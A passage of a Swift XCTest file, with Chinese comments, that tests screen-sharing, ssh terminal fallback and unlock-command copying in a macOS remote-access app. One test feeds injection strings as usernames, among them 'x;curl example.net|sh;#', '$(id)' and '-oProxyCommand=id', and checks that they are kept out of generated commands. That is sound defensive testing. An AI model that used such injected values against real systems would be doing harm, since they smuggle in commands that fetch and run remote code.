            await expect("照旧打开") { calls.opened.map(\.absoluteString) == ["vnc://\(address)"] }
        }
        XCTAssertEqual(calls.failures, [])
        XCTAssertEqual(knocks.load(ordering: .relaxed), 0, "也不去敲别人的门")
    }

    /// 没有回音要等两秒才知道。人会再点几下，不能一下打开好几个。
    func testClickingAgainWhileKnockingOpensScreenSharingOnce() async throws {
        let isWaiting = Mutex(true)
        let (runtime, host, calls, _) = try await startPaired(inspector: Self.inspector { _ in
            while isWaiting.withLock({ $0 }), !Task.isCancelled { await pause(5) }
            return .silent
        }), id = host.peer.id
        for _ in 0..<3 {
            runtime.model.perform(.openScreenSharing(id))
            await pause(20)
        }
        XCTAssertEqual(calls.opened, [])
        isWaiting.withLock { $0 = false }
        await expect("打开") { !calls.opened.isEmpty }
        await pause(50)
        XCTAssertEqual(calls.opened.count, 1)
        runtime.model.perform(.openScreenSharing(id))
        await expect("以后还能再点") { calls.opened.count == 2 }
    }

    /// 同样的情况，关掉了远程窗口，终端还开着。只剩猜的地址，猜错了要自己换。
    func testATerminalThatOutlivesTheWindowFindsTheAddressThatWorks() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { phase(runtime, host) == .connected && runtime.model.sessions[id]?.terminal != nil && book.hosts.first?.lastConnectedAt != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id]), tried = calls.local.folder.appending(path: "ssh/tried")
        let behavior = """
            while [ "$1" != -- ]; do shift; done
            echo "$2" >> "$dir/tried"
            [ "$2" = 100.64.0.12 ] && exec sleep 60
            echo 'ssh: connect to host 127.0.0.5 port 22: Operation timed out' > "$log"; exit 255
            """
        session.route = .init(kind: .privateNetwork, address: "100.64.0.12")
        try book.update(id) { ($0.lastAddress, $0.addresses) = ("100.64.0.12", ["127.0.0.5", "100.64.0.12"]) }
        for (when, addresses) in [("窗口开着，用画面走着的", "100.64.0.12\n"), ("窗口关了", "127.0.0.5\n100.64.0.12\n")] {
            runtime.model.perform(.openTerminal(id))
            try Data(behavior.utf8).write(to: calls.local.folder.appending(path: "ssh/behavior"))
            let terminal = try XCTUnwrap(calls.shown.last as? TerminalWindowController)
            terminal.connection.connect()
            await expect(when) { (try? String(contentsOf: tried, encoding: .utf8)) == addresses }
            terminal.close()
            try FileManager.default.removeItem(at: tried)
            calls.remoteWindow?.close()
        }
    }

    /// 用户名是连上之后另外送来的，被控机要先问自己的端口，可能晚一会儿。漏记的话，它重启后的解锁命令里没有用户名，登录不上。
    func testAUserNameThatArrivesAfterConnectingIsRememberedToo() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil && book.hosts.first?.lastConnectedAt != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        session.terminal = terminal(of: "late")
        await expect("记下用户名") { book.hosts.first?.terminal?.userName == "late" }
        runtime.model.perform(.disconnect(id))
        runtime.model.perform(.copyUnlockCommand(id))
        XCTAssertEqual(calls.copied, ["ssh late@127.0.0.1"])
    }

    /// 用户名是被控机报来的，命令却是人粘贴到终端里运行的：名字里带着分号或换行，粘贴的那一刻就执行了。
    func testAHostileUserNameNeverReachesACommand() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { phase(runtime, host) == .connected && runtime.model.sessions[id]?.terminal != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        for name in ["x;curl example.net|sh;#", "x\nid", "-oProxyCommand=id", "$(id)", ""] {
            try book.update(id) { ($0.terminal, $0.lastConnectedAt) = (nil, nil) }
            session.terminal = terminal(of: name)
            session.phase = .reconnecting(since: .now)
            await expect("又连上") { book.hosts.first?.lastConnectedAt != nil }
            XCTAssertNil(book.hosts.first?.terminal, name)
            // 以前存下的也不能用。
            try book.update(id) { $0.terminal = terminal(of: name) }
            runtime.model.perform(.copyUnlockCommand(id))
            XCTAssertEqual(calls.copied.last, "ssh 127.0.0.1")
            calls.opened = []
            runtime.model.perform(.openScreenSharing(id))
            await expect("打开") { calls.opened.map(\.absoluteString) == ["vnc://127.0.0.1"] }
        }
    }

    /// 远程窗口上的按钮按下去就说「已拷贝」，没拷成要在同一个地方改口，不能再弹一个框。
    func testFailingToCopyFromTheRemoteWindowIsSaidThere() async throws {
        let (runtime, host, calls, _) = try await startPaired(addresses: [])
        runtime.model.perform(.connect(host.peer.id))
        await expect("连不上") { phase(runtime, host) == .ended(.unreachable) }
        let session = try XCTUnwrap(runtime.model.sessions[host.peer.id])
        session.notice = "解锁命令已拷贝"
        session.perform(.copyUnlockCommand)
        XCTAssertEqual(session.notice?.contains("地址"), true, session.notice ?? "")
        session.notice = nil
        session.perform(.openScreenSharing)
        XCTAssertEqual(session.notice?.contains("地址"), true, "「屏幕共享」打不开也在这里说")
        XCTAssertTrue(calls.failures.isEmpty && calls.copied.isEmpty)
    }
}
